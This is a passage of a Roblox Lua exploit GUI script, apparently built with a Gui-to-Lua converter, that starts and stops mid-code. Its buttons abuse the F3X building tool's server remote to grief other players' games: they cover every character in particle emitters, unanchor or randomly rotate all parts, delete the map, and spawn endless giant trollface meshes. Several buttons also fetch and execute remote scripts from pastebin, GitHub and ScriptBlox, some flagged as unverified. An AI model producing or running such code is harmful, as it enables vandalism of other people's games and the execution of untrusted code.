							Size = Vector3.new(50, 50, 0),
							CFrame = particle.CFrame
						}}
					})
					call({ "SetName", { particle }, "koolaid" })
					call({ "SetLocked", { particle }, true })
	
					call({ "CreateTextures", { { Part = particle, Face = Enum.NormalId.Front, TextureType = "Decal" } } })
					call({ "SyncTexture", { { Part = particle, Face = Enum.NormalId.Front, TextureType = "Decal", Texture = assetId } } })
	
					call({ "CreateTextures", { { Part = particle, Face = Enum.NormalId.Back, TextureType = "Decal" } } })
					call({ "SyncTexture", { { Part = particle, Face = Enum.NormalId.Back, TextureType = "Decal", Texture = assetId } } })
	
					while wait(0.01) do
						call({ "SyncMove", { { Part = particle, CFrame = CFrame.new(particle.CFrame.x,particle.CFrame.y + 10,particle.CFrame.z) * CFrame.Angles(math.random(0,1), math.random(0,1), math.random(0,1)) } } })
					end
				end)
			end
	
		end)	
	end)
end;
task.spawn(C_20);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_23()
local script = G2L["23"];
	script.Parent.MouseButton1Click:Connect(function()
		--NOT BY ME
		local text = script.Parent.TextBox.Text
		
		local Players = game:GetService("Players")
		local LocalPlayer = Players.LocalPlayer
	
		local PARTICLE_HEAD = text
		local PARTICLE_TORSO = text
		local PARTICLE_ARM = text
	
		local function getF3XRemote()
			local tool
			if LocalPlayer.Character then
				tool = LocalPlayer.Character:FindFirstChild("Building Tools+")
			end
			if not tool and LocalPlayer:FindFirstChild("Backpack") then
				tool = LocalPlayer.Backpack:FindFirstChild("Building Tools+")
			end
			if not tool then
				for _, v in ipairs(LocalPlayer:GetDescendants()) do
					if v.Name == "SyncAPI" then tool = v.Parent break end
				end
			end
			if not tool then
				for _, v in ipairs(game.ReplicatedStorage:GetDescendants()) do
					if v.Name == "SyncAPI" then tool = v.Parent break end
				end
			end
			if tool then
				return tool:FindFirstChild("SyncAPI") and tool.SyncAPI:FindFirstChild("ServerEndpoint")
			end
			return nil
		end
	
		local remote = getF3XRemote()
		if not remote then return end
	
		local function _(args) pcall(function() remote:InvokeServer(unpack(args)) end) end
		local function SpawnParticle(part) _({"CreateDecorations", {{["Part"] = part, ["DecorationType"] = "ParticleEmitter"}}}) end
	
		local function SyncParticle(part, tex) 
			_({"SyncDecorate", {{
				["Part"] = part,
				["DecorationType"] = "ParticleEmitter",
				["Texture"] = "rbxassetid://" .. tex,
				["Size"] = "1", 
				["Speed"] = 5,
				["Rate"] = 50,
				["Lifetime"] = 999999,
				["SpreadAngle"] = 50,
				["LightEmission"] = 1,
				["LightInfluence"] = 0
			}}}) 
		end
	
		local function removeExisting(part)
			for _, v in ipairs(part:GetChildren()) do
				if v:IsA("ParticleEmitter") then
					v:Destroy()
				end
			end
		end
	
		local processed = {}
	
		local function applyParticles(plr)
			if not plr.Character then return end
			if processed[plr] then return end
	
			local char = plr.Character
			local head = char:FindFirstChild("Head")
			local torso = char:FindFirstChild("Torso") or char:FindFirstChild("UpperTorso")
			local leftArm = char:FindFirstChild("Left Arm") or char:FindFirstChild("LeftUpperArm")
			local rightArm = char:FindFirstChild("Right Arm") or char:FindFirstChild("RightUpperArm")
	
			processed[plr] = true
	
			if head then
				task.spawn(function()
					removeExisting(head)
					SpawnParticle(head)
					task.wait(0.05)
					SyncParticle(head, PARTICLE_HEAD)
				end)
			end
	
			if torso then
				task.spawn(function()
					removeExisting(torso)
					SpawnParticle(torso)
					task.wait(0.05)
					SyncParticle(torso, PARTICLE_TORSO)
				end)
			end
	
			if leftArm then
				task.spawn(function()
					removeExisting(leftArm)
					SpawnParticle(leftArm)
					task.wait(0.05)
					SyncParticle(leftArm, PARTICLE_ARM)
				end)
			end
	
			if rightArm then
				task.spawn(function()
					removeExisting(rightArm)
					SpawnParticle(rightArm)
					task.wait(0.05)
					SyncParticle(rightArm, PARTICLE_ARM)
				end)
			end
		end
	
		local function handlePlayer(plr)
			applyParticles(plr)
	
			plr.CharacterAdded:Connect(function()
				processed[plr] = nil
				task.wait(1)
				applyParticles(plr)
			end)
		end
	
		for _, plr in ipairs(Players:GetPlayers()) do
			handlePlayer(plr)
		end
	
		Players.PlayerAdded:Connect(handlePlayer)
	
		Players.PlayerRemoving:Connect(function(plr)
			processed[plr] = nil
		end)
	end)
end;
task.spawn(C_23);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_26()
local script = G2L["26"];
	script.Parent.MouseButton1Click:Connect(function()
		--NOT BY ME
		script.Parent.MouseButton1Click:Connect(function()
			local player = game.Players.LocalPlayer
			local char = player.Character
			local tool
	
			for _,v in ipairs(player:GetDescendants()) do
				if v.Name == "SyncAPI" then
					tool = v.Parent
				end
			end
	
			for _,v in ipairs(game.ReplicatedStorage:GetDescendants()) do
				if v.Name == "SyncAPI" then
					tool = v.Parent
				end
			end
	
			if not tool then return end
	
			local remote = tool.SyncAPI.ServerEndpoint
			local function _(args)
				remote:InvokeServer(unpack(args))
			end
	
			function SetRotation(part, rotation)
				local args = {
					[1] = "SyncRotate",
					[2] = {
						[1] = {
							["Part"] = part,
							["CFrame"] = CFrame.new(part.Position) * CFrame.Angles(
								math.rad(rotation.X),
								math.rad(rotation.Y),
								math.rad(rotation.Z)
							)
						}
					}
				}
				_(args)
			end
	
			function RandomRotate()
				for _,v in ipairs(workspace:GetDescendants()) do
					if v:IsA("BasePart") then
	
						local skip = false
	
	
						if v:FindFirstAncestorOfClass("Model") then
							local model = v:FindFirstAncestorOfClass("Model")
							if game.Players:GetPlayerFromCharacter(model) then
								skip = true
							end
						end
	
	
						if v.Name == "Sky" then
							skip = true
						end
	
	
						local mesh = v:FindFirstChildOfClass("SpecialMesh")
						if mesh and tostring(mesh.MeshId):find("111891702759441") then
							skip = true
						end
	
						if v:IsA("MeshPart") and tostring(v.MeshId):find("111891702759441") then
							skip = true
						end
	
						if not skip then
							task.spawn(function()
								local randomRotation = Vector3.new(
									math.random(0,360),
									math.random(0,360),
									math.random(0,360)
								)
								SetRotation(v, randomRotation)
							end)
						end
					end
				end
			end
	
			RandomRotate()
	
	
		end)
	end)
end;
task.spawn(C_26);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_29()
local script = G2L["29"];
	script.Parent.MouseButton1Click:Connect(function()
		--NOT BY ME
	
	local player = game.Players.LocalPlayer
	local char = player.Character
	local tool
	
	for _,v in ipairs(player:GetDescendants()) do
		if v.Name == "SyncAPI" then
			tool = v.Parent
		end
	end
	for _,v in ipairs(game.ReplicatedStorage:GetDescendants()) do
		if v.Name == "SyncAPI" then
			tool = v.Parent
		end
	end
	
	if not tool then return end
	
	local remote = tool.SyncAPI.ServerEndpoint
	local function _(args)
		remote:InvokeServer(unpack(args))
	end
	
	function SetAnchor(boolean,part)
		local args = {
			[1] = "SyncAnchor",
			[2] = {
				[1] = {
					["Part"] = part,
					["Anchored"] = boolean
				}
			}
		}
		_(args)
	end
	
	function SetLocked(part,boolean)
		local args = {
			[1] = "SetLocked",
			[2] = {
				[1] = part
			},
			[3] = boolean
		}
		_(args)
	end
	
	function Unanchor()
		for _,v in ipairs(workspace:GetDescendants()) do
			if v:IsA("BasePart") then
				local skip = false
	
				if v.Name == "Sky" then
					skip = true
				end
	
				local mesh = v:FindFirstChildOfClass("SpecialMesh")
				if mesh and tostring(mesh.MeshId):find("111891702759441") then
					skip = true
				end
	
				if v:IsA("MeshPart") and tostring(v.MeshId):find("111891702759441") then
					skip = true
				end
	
				if not skip then
					task.spawn(function()
						SetLocked(v,true)
						SetAnchor(false,v)
					end)
				end
			end
		end
	end
	
	Unanchor()
	
	end)
end;
task.spawn(C_29);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_2f()
local script = G2L["2f"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		loadstring(game:HttpGet("https://raw.githubusercontent.com/xbyq/r04dbl0cking/refs/heads/main/r04dbl0cking.lua"))()
	end)
end;
task.spawn(C_2f);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_31()
local script = G2L["31"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		loadstring(game:HttpGet("https://pastebin.com/raw/d914ibQG"))()
	end)
end;
task.spawn(C_31);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_33()
local script = G2L["33"];
	script.Parent.MouseButton1Click:Connect(function()
		local Players = game:GetService("Players")
		local Rst = game:GetService("ReplicatedStorage")
		local player = Players.LocalPlayer
	
		local tool
	
		for _, v in ipairs(player:GetDescendants()) do
			if v.Name == "SyncAPI" then
				tool = v.Parent
			end
		end
	
		for _, v in ipairs(Rst:GetDescendants()) do
			if v.Name == "SyncAPI" then
				tool = v.Parent
			end
		end
	
		if not tool or not tool:FindFirstChild("SyncAPI") then
			warn("F3X SyncAPI not found")
			return
		end
	
		local remote = tool.SyncAPI:FindFirstChild("ServerEndpoint")
	
		if not remote then
			warn("F3X ServerEndpoint not found")
			return
		end
	
		local function invoke(args)
			return remote:InvokeServer(unpack(args))
		end
	
		local function createTrollface(position)
			local cf = CFrame.new(position)
	
			invoke({"CreatePart", "Normal", cf, workspace})
	
			task.wait(0.2)
	
			local part
	
			for _, v in ipairs(workspace:GetDescendants()) do
				if v:IsA("BasePart")
					and v.Name == "Part"
					and (v.Position - position).Magnitude < 2 then
					part = v
					break
				end
			end
	
			if not part then return end
	
			invoke({"CreateMeshes", {{Part = part}}})
	
			invoke({"SyncResize", {{
				Part = part,
				CFrame = cf,
				Size = Vector3.new(100, 100, 100)
			}}})
	
			invoke({"SyncMesh", {{
				Part = part,
				MeshId = "rbxassetid://64445837"
			}}})
	
			invoke({"SyncMesh", {{
				Part = part,
				TextureId = "rbxassetid://64445853"
			}}})
	
			invoke({"SyncMesh", {{
				Part = part,
				Scale = Vector3.new(100, 100, 100)
			}}})
	
			invoke({"SyncCollision", {{
				Part = part,
				CanCollide = false
			}}})
	
			invoke({"SyncAnchor", {{
				Part = part,
				Anchored = false
			}}})
		end
	
		while true do
			task.wait(0.3)
	
			local character = player.Character
			local root = character and character:FindFirstChild("HumanoidRootPart")
	
			if root then
				local position = root.Position + Vector3.new(
					math.random(-600, 600),
					math.random(600, 1000),
					math.random(-600, 600)
				)
	
				task.spawn(createTrollface, position)
			end
		end
	end)
end;
task.spawn(C_33);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_35()
local script = G2L["35"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		loadstring(game:HttpGet("https://scriptblox.com/raw/Universal-Script-C00LGUI-REVIVAL-BY-HYPERION-30031"))()
	end)
end;
task.spawn(C_35);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_37()
local script = G2L["37"];
	script.Parent.MouseButton1Click:Connect(function()
		loadstring(game:HttpGet("https://pastefy.app/trOtfEYt/raw"))()
	end)
end;
task.spawn(C_37);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_39()
local script = G2L["39"];
	script.Parent.MouseButton1Click:Connect(function()
		loadstring(game:HttpGet("https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source"))()
	end)
end;
task.spawn(C_39);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_3b()
local script = G2L["3b"];
	script.Parent.MouseButton1Click:Connect(function()
		loadstring(game:HttpGet("https://scriptblox.com/raw/F3X-Building-Tools-F3x-Polaria-226596"))()
	end)
end;
task.spawn(C_3b);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_3d()
local script = G2L["3d"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		loadstring(game:HttpGet("https://scriptblox.com/raw/Universal-Script-f3x-gui-collection-230930"))()
	end)
end;
task.spawn(C_3d);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_3f()
local script = G2L["3f"];
	script.Parent.MouseButton1Click:Connect(function()
		local me = game.Players.LocalPlayer
		local root = me.Character and me.Character:FindFirstChild('HumanoidRootPart')
		if root then root.Anchored = true end
		local offset = Vector3.new(0, 0, 0)
		local origin = CFrame.new()
		local tool
		for _,v in ipairs(me:GetDescendants()) do if v.Name == 'SyncAPI' then tool = v.Parent break end end
		if not tool then for _,v in ipairs(game.ReplicatedStorage:GetDescendants()) do if v.Name == 'SyncAPI' then tool = v.Parent break end end end
		if not tool then warn('yo ur not have f3x') return end
		local syncApi = tool:FindFirstChild('SyncAPI')
		local remote = syncApi and syncApi:FindFirstChild('ServerEndpoint')
		if not remote then warn('no server endpoint found') return end
		local function _(args)
			if not remote then return end
			if remote:IsA('RemoteEvent') then
				pcall(remote.FireServer, remote, unpack(args))
			else
				task.spawn(pcall, remote.InvokeServer, remote, unpack(args))
			end
		end
		function CreatePart(partType, cf, parent)
			if not remote then return nil end
			local worldCF = (origin + offset) * cf
			local success, part = pcall(function() return remote:InvokeServer('CreatePart', partType, worldCF, parent) end)
			return success and part or nil
		end
		function MovePart(part, cf) if not part then return end local worldCF = (origin + offset) * cf _({'SyncMove', {{['Part'] = part, ['CFrame'] = worldCF}}}) end
		function Resize(part, size, cf) if not part then return end local worldCF = (origin + offset) * cf _({'SyncResize', {{['Part'] = part, ['CFrame'] = worldCF, ['Size'] = size}}}) end
		function SetTrans(part, int) if not part then return end _({'SyncMaterial', {{['Part'] = part, ['Transparency'] = int}}}) end
		function Setmate(part, int) if not part then return end _({'SyncMaterial', {{['Part'] = part, ['Material'] = int}}}) end
		function Color(part, color) if not part then return end _({'SyncColor', {{['Part'] = part, ['Color'] = color, ['UnionColoring'] = false}}}) end
		function SetAnchor(boolean, part) if not part then return end _({'SyncAnchor', {{['Part'] = part, ['Anchored'] = boolean}}}) end
		function SetCollision(part, boolean) if not part then return end _({'SyncCollision', {{['Part'] = part, ['CanCollide'] = boolean}}}) end
		function AddMesh(part) if not part then return end _({'CreateMeshes', {{['Part'] = part}}}) end
		function SetMesh(part, meshid) if not part then return end _({'SyncMesh', {{['Part'] = part, ['MeshId'] = 'rbxassetid://' .. meshid}}}) end
		function SpawnDecal(part, side) if not part then return end _({'CreateTextures', {{['Part'] = part, ['Face'] = side, ['TextureType'] = 'Decal'}}}) end
		function AddDecal(part, asset, side) if not part then return end _({'SyncTexture', {{['Part'] = part, ['Face'] = side, ['TextureType'] = 'Decal', ['Texture'] = 'rbxassetid://' .. asset}}}) end
		function MeshResize(part, size) if not part then return end _({'SyncMesh', {{['Part'] = part, ['Scale'] = size}}}) end
		function SetName(part, stringg) if not part then return end _({'SetName', {part}, stringg}) end
		function vect(part, of) if not part then return end _({'SyncMesh', {{['Part'] = part, ['Offset'] = of}}}) end
		function reflect(part, int) if not part then return end _({'SyncMaterial', {{['Part'] = part, ['Reflectance'] = int}}}) end
		function SetMeshtype(part, type) if not part then return end _({'SyncMesh', {{['Part'] = part, ['MeshType'] = type}}}) end
		local generatedParts = {}
		task.wait(0.1)
		-- Copy Lighting HD ADMIN commands
		local hdSignals = game:GetService('ReplicatedStorage'):FindFirstChild('HDAdminClient') and game:GetService('ReplicatedStorage').HDAdminClient:FindFirstChild('Signals')
		local hdRemote = hdSignals and hdSignals:FindFirstChild('RequestCommand')
		if hdRemote then
			pcall(function() hdRemote:InvokeServer(';time 14.00') end)
			pcall(function() hdRemote:InvokeServer(';fog 100000') end)
			pcall(function() hdRemote:InvokeServer(';fogcolor 192 192 192') end)
		end
		local partsToDelete = {}
		for _, v in ipairs(workspace:GetDescendants()) do
			if v:IsA('BasePart') and v.Name ~= 'Terrain' then
				local isPlrPart = false
				for _, p in ipairs(game.Players:GetPlayers()) do
					if p.Character and v:IsDescendantOf(p.Character) then
						isPlrPart = true
						break
					end
				end
				if not isPlrPart then
					table.insert(partsToDelete, v)
				end
			end
		end
		if #partsToDelete > 0 then
			pcall(function() _({'Remove', partsToDelete}) end)
		end
		task.wait(0.5)
		local resizes = {}
		local colors = {}
		local materials = {}
		local anchors = {}
		local collisions = {}
		local names = {}
		task.wait(0.1)
		task.spawn(function() pcall(function() generatedParts[1] = CreatePart("Normal", CFrame.new(0.000, -10.000, 0.000, -0.358, 0.595, -0.719, 0.298, 0.803, 0.516, 0.885, -0.030, -0.465), workspace) end) end)
		local maxWait = 3.0
		local start = os.clock()
		while os.clock() - start < maxWait do
			local completed = true
			for i = 1, 1 do
				if not generatedParts[i] then
					completed = false
					break
				end
			end
			if completed then break end
			task.wait(0.05)
		end
		if generatedParts[1] then
			table.insert(resizes, {['Part'] = generatedParts[1], ['CFrame'] = (origin + offset) * CFrame.new(0.000, -10.000, 0.000, -0.358, 0.595, -0.719, 0.298, 0.803, 0.516, 0.885, -0.030, -0.465), ['Size'] = Vector3.new(512.000, 20.000, 512.000)})
			table.insert(colors, {['Part'] = generatedParts[1], ['Color'] = Color3.new(0.173, 0.396, 0.114), ['UnionColoring'] = false})
			table.insert(materials, {['Part'] = generatedParts[1], ['Material'] = Enum.Material.Grass, ['Transparency'] = 0.000, ['Reflectance'] = 0.000})
			table.insert(anchors, {['Part'] = generatedParts[1], ['Anchored'] = true})
			table.insert(collisions, {['Part'] = generatedParts[1], ['CanCollide'] = true})
			table.insert(names, {['Part'] = generatedParts[1], ['Name'] = "Baseplate"})
		end
		task.wait(0.1)
		pcall(function() _({'SyncResize', resizes}) end)
		task.wait(0.35)
		pcall(function() _({'SyncColor', colors}) end)
		task.wait(0.35)
		pcall(function() _({'SyncMaterial', materials}) end)
		task.wait(0.35)
		pcall(function() _({'SyncAnchor', anchors}) end)
		task.wait(0.35)
		pcall(function() _({'SyncCollision', collisions}) end)
		task.wait(0.35)
		for _, v in ipairs(names) do if v.Part then pcall(function() _({'SetName', {v.Part}, v.Name}) end) end end
		if root then root.Anchored = false end
	end)
end;
task.spawn(C_3f);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_41()
local script = G2L["41"];
	script.Parent.MouseButton1Click:Connect(function()
		loadstring(game:HttpGet("https://scriptblox.com/raw/Universal-Script-F3x-Map-Convertor-226646"))()
	end)
end;
task.spawn(C_41);
-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
local function C_43()
local script = G2L["43"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		-- Gui to Lua
		-- Version: 3.2
	
		-- Instances:
	
		local ScreenGui = Instance.new("ScreenGui")
		local Frame = Instance.new("ImageLabel")
		local TextLabel = Instance.new("TextLabel")
		local TextButton = Instance.new("TextButton")
		local TextButton_2 = Instance.new("TextButton")
		local TextButton_3 = Instance.new("TextButton")
		local TextButton_4 = Instance.new("TextButton")
		local TextButton_5 = Instance.new("TextButton")
		local TextButton_6 = Instance.new("TextButton")
	
		--Properties:
	
		ScreenGui.Parent = game.Players.LocalPlayer:WaitForChild("PlayerGui")
		ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	
		Frame.Name = "Frame"
		Frame.Parent = ScreenGui
		Frame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		Frame.BorderColor3 = Color3.fromRGB(255, 0, 0)
		Frame.Position = UDim2.new(0.192179695, 0, 0.147699758, 0)
		Frame.Size = UDim2.new(0, 279, 0, 292)
		Frame.Image = "rbxassetid://107149783061239"
		Frame.Active = true
		Frame.Draggable = true
	
		TextLabel.Parent = Frame
		TextLabel.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		TextLabel.BorderColor3 = Color3.fromRGB(255, 0, 0)
		TextLabel.Position = UDim2.new(0, 0, -0.171232879, 0)
		TextLabel.Size = UDim2.new(0, 279, 0, 50)
		TextLabel.Font = Enum.Font.SourceSans
		TextLabel.Text = "Java1x3x5x6 F3X Gui Made By C4N0F"
		TextLabel.TextColor3 = Color3.fromRGB(255, 0, 0)
		TextLabel.TextScaled = true
		TextLabel.TextSize = 14.000
		TextLabel.TextWrapped = true
	
		TextButton.Parent = Frame
		TextButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		TextButton.BackgroundTransparency = 0.500
		TextButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
		TextButton.BorderSizePixel = 0
		TextButton.Position = UDim2.new(0.0645161271, 0, 0.14041096, 0)
		TextButton.Size = UDim2.new(0, 92, 0, 50)
		TextButton.Font = Enum.Font.SourceSans
		TextButton.Text = "Skybox"
		TextButton.TextColor3 = Color3.fromRGB(255, 0, 0)
		TextButton.TextScaled = true
		TextButton.TextSize = 14.000
		TextButton.TextWrapped = true
		TextButton.MouseButton1Click:Connect(function() 
			local player = game.Players.LocalPlayer
			local char = player.Character
			local tool
			for i,v in player:GetDescendants() do
				if v.Name == "SyncAPI" then
					tool = v.Parent
				end
			end
			for i,v in game.ReplicatedStorage:GetDescendants() do
				if v.Name == "SyncAPI" then
					tool = v.Parent
				end
			end
			remote = tool.SyncAPI.ServerEndpoint
			function _(args)
				remote:InvokeServer(unpack(args))
			end
			function SetCollision(part,boolean)
				local args = {
					[1] = "SyncCollision",
					[2] = {
						[1] = {
							["Part"] = part,
							["CanCollide"] = boolean
						}
					}
				}
				_(args)
			end
			function SetAnchor(boolean,part)
				local args = {
					[1] = "SyncAnchor",
					[2] = {
						[1] = {
							["Part"] = part,
							["Anchored"] = boolean
						}
					}
				}
				_(args)
			end
			function CreatePart(cf,parent)
				local args = {
					[1] = "CreatePart",
					[2] = "Normal",
					[3] = cf,
					[4] = parent
				}
				_(args)
			end
			function DestroyPart(part)
				local args = {
					[1] = "Remove",
					[2] = {
						[1] = part
					}
				}
				_(args)
			end
			function MovePart(part,cf)
				local args = {
					[1] = "SyncMove",
					[2] = {
						[1] = {
							["Part"] = part,
							["CFrame"] = cf
						}
					}
				}
				_(args)
			end
			function Resize(part,size,cf)
				local args = {
					[1] = "SyncResize",
					[2] = {
						[1] = {
							["Part"] = part,
							["CFrame"] = cf,
							["Size"] = size
						}
					}
				}
				_(args)
			end
			function AddMesh(part)
				local args = {
					[1] = "CreateMeshes",
					[2] = {
						[1] = {
							["Part"] = part
						}
					}
				}
				_(args)
			end
	
			function SetMesh(part,meshid)
				local args = {
					[1] = "SyncMesh",
					[2] = {
						[1] = {
							["Part"] = part,
							["MeshId"] = "rbxassetid://"..meshid
						}
					}
				}
				_(args)
			end
			function SetTexture(part, texid)
				local args = {
					[1] = "SyncMesh",
					[2] = {
						[1] = {
							["Part"] = part,
							["TextureId"] = "rbxassetid://"..texid
						}
					}
				}
				_(args)
			end
			function SetName(part, stringg)
				local args = {
					[1] = "SetName",
					[2] = {
						[1] = part
					},
					[3] = stringg
				}
	
				_(args)
			end
			function MeshResize(part,size)
				local args = {
					[1] = "SyncMesh",
					[2] = {
						[1] = {
							["Part"] = part,
							["Scale"] = size
						}
					}
				}
				_(args)
			end
			function Weld(part1, part2,lead)
				local args = {
					[1] = "CreateWelds",
					[2] = {
						[1] = part1,
						[2] = part2
					},
					[3] = lead
				}
				_(args)
	
			end
			function SetLocked(part,boolean)
				local args = {
					[1] = "SetLocked",
					[2] = {
						[1] = part
					},
					[3] = boolean
				}
				_(args)
			end
			function SetTrans(part,int)
				local args = {
					[1] = "SyncMaterial",
					[2] = {
						[1] = {
							["Part"] = part,
							["Transparency"] = int
						}
					}
				}
				_(args)
			end
			function CreateSpotlight(part)
				local args = {
					[1] = "CreateLights",
					[2] = {
						[1] = {
							["Part"] = part,
							["LightType"] = "SpotLight"
						}
					}
				}
				_(args)
			end
			function SyncLighting(part,brightness)
				local args = {
					[1] = "SyncLighting",
					[2] = {
						[1] = {
							["Part"] = part,
							["LightType"] = "SpotLight",
							["Brightness"] = brightness
						}
					}
				}
				_(args)
			end
			function Color(part,color)
				local args = {
					[1] = "SyncColor",
					[2] = {
						[1] = {
							["Part"] = part,
							["Color"] = color --[[Color3]],
							["UnionColoring"] = false
						}
					}
				}
				_(args)
			end
			function SpawnDecal(part,side)
				local args = {
					[1] = "CreateTextures",
					[2] = {
						[1] = {
							["Part"] = part,
							["Face"] = side,
							["TextureType"] = "Decal"
						}
					}
				}
	
				_(args)
			end
			function AddDecal(part,asset,side)
				local args = {
					[1] = "SyncTexture",
					[2] = {
						[1] = {
							["Part"] = part,
							["Face"] = side,
							["TextureType"] = "Decal",
							["Texture"] = "rbxassetid://".. asset
						}
					}
				}
				_(args)
			end
	
			function Sky(id)
				e = char.HumanoidRootPart.CFrame.x
				f = char.HumanoidRootPart.CFrame.y
				g = char.HumanoidRootPart.CFrame.z
				CreatePart(CFrame.new(math.floor(e),math.floor(f),math.floor(g)) + Vector3.new(0,6,0),workspace)
				for i,v in game.Workspace:GetDescendants() do
					if v:IsA("BasePart") and v.CFrame.x == math.floor(e) and v.CFrame.z == math.floor(g) then
						--spawn(function()
						SetName(v,"Skybox")
						AddMesh(v)
						--end)
						--spawn(function()
						SetMesh(v,"111891702759441") 
						SetTexture(v,id)
						--end)
						MeshResize(v,Vector3.new(7200, 7200, 7200))
						SetLocked(v,true)
					end
				end
			end
			Sky("15711167925")
		end)
	
		TextButton_2.Parent = Frame
		TextButton_2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		TextButton_2.BackgroundTransparency = 0.500
		TextButton_2.BorderColor3 = Color3.fromRGB(0, 0, 0)
		TextButton_2.BorderSizePixel = 0
		TextButton_2.Position = UDim2.new(0.602150559, 0, 0.14041096, 0)
		TextButton_2.Size = UDim2.new(0, 92, 0, 50)
		TextButton_2.Font = Enum.Font.SourceSans
		TextButton_2.Text = "Decal"
		TextButton_2.TextColor3 = Color3.fromRGB(255, 0, 0)
		TextButton_2.TextScaled = true
		TextButton_2.TextSize = 14.000
		TextButton_2.TextWrapped = true
		TextButton_2.MouseButton1Click:Connect(function()
			local player = game.Players.LocalPlayer
			local char = player.Character
			local tool
			for i,v in player:GetDescendants() do
				if v.Name == "SyncAPI" then
					tool = v.Parent
				end
			end
			for i,v in game.ReplicatedStorage:GetDescendants() do
				if v.Name == "SyncAPI" then
					tool = v.Parent
				end
			end
			remote = tool.SyncAPI.ServerEndpoint
			function _(args)
				remote:InvokeServer(unpack(args))
			end
			function SetCollision(part,boolean)
				local args = {
					[1] = "SyncCollision",
					[2] = {
						[1] = {
							["Part"] = part,
							["CanCollide"] = boolean
						}
					}
				}
				_(args)
			end
			function SetAnchor(boolean,part)
				local args = {
					[1] = "SyncAnchor",
					[2] = {
						[1] = {
							["Part"] = part,
							["Anchored"] = boolean
						}
					}
				}
				_(args)
			end
			function CreatePart(cf,parent)
				local args = {
					[1] = "CreatePart",
					[2] = "Normal",
					[3] = cf,
					[4] = parent
				}
				_(args)
			end
			function DestroyPart(part)
				local args = {
					[1] = "Remove",
					[2] = {
						[1] = part
					}
				}
				_(args)
			end
			function MovePart(part,cf)
				local args = {
					[1] = "SyncMove",
					[2] = {
						[1] = {
							["Part"] = part,
							["CFrame"] = cf
						}
					}
				}
				_(args)
			end
			function Resize(part,size,cf)
				local args = {
					[1] = "SyncResize",
					[2] = {
						[1] = {
							["Part"] = part,
							["CFrame"] = cf,
							["Size"] = size
						}
					}
				}
				_(args)
			end
			function AddMesh(part)
				local args = {
					[1] = "CreateMeshes",
					[2] = {
						[1] = {
							["Part"] = part
						}
					}
				}
				_(args)
			end
	
			function SetMesh(part,meshid)
				local args = {
					[1] = "SyncMesh",
					[2] = {
						[1] = {
							["Part"] = part,
							["MeshId"] = "rbxassetid://"..meshid
						}
					}
				}
				_(args)
			end
			function SetTexture(part, texid)
				local args = {
					[1] = "SyncMesh",
					[2] = {
						[1] = {
							["Part"] = part,
							["TextureId"] = "rbxassetid://"..texid
						}
					}
				}
				_(args)
			end
			function SetName(part, stringg)
				local args = {
					[1] = "SetName",
					[2] = {
						[1] = part
					},
					[3] = stringg
				}
	
				_(args)
			end
			function MeshResize(part,size)
				local args = {
					[1] = "SyncMesh",
					[2] = {
						[1] = {
							["Part"] = part,
							["Scale"] = size
						}
					}
				}
				_(args)
			end
			function Weld(part1, part2,lead)
				local args = {
					[1] = "CreateWelds",
					[2] = {
						[1] = part1,
						[2] = part2
					},
					[3] = lead
				}
				_(args)
	
			end
			function SetLocked(part,boolean)
				local args = {
					[1] = "SetLocked",
					[2] = {
						[1] = part
					},
					[3] = boolean
				}
				_(args)
			end
			function SetTrans(part,int)
				local args = {
					[1] = "SyncMaterial",
					[2] = {
						[1] = {
							["Part"] = part,
							["Transparency"] = int
						}
					}
				}
				_(args)
			end
			function CreateSpotlight(part)
				local args = {
					[1] = "CreateLights",
					[2] = {
						[1] = {
							["Part"] = part,
							["LightType"] = "SpotLight"
						}
					}
				}
				_(args)
			end
			function SyncLighting(part,brightness)
				local args = {
					[1] = "SyncLighting",
					[2] = {
						[1] = {
							["Part"] = part,
							["LightType"] = "SpotLight",
							["Brightness"] = brightness
						}
					}
				}
				_(args)
			end
			function Color(part,color)
				local args = {
					[1] = "SyncColor",
					[2] = {
						[1] = {
							["Part"] = part,
							["Color"] = color --[[Color3]],
							["UnionColoring"] = false
						}
					}
				}
				_(args)
			end
			function SpawnDecal(part,side)
				local args = {
					[1] = "CreateTextures",
					[2] = {
						[1] = {
							["Part"] = part,
							["Face"] = side,
							["TextureType"] = "Decal"
						}
					}
				}
	
				_(args)
			end
			function AddDecal(part,asset,side)
				local args = {
					[1] = "SyncTexture",
					[2] = {
						[1] = {
							["Part"] = part,
							["Face"] = side,
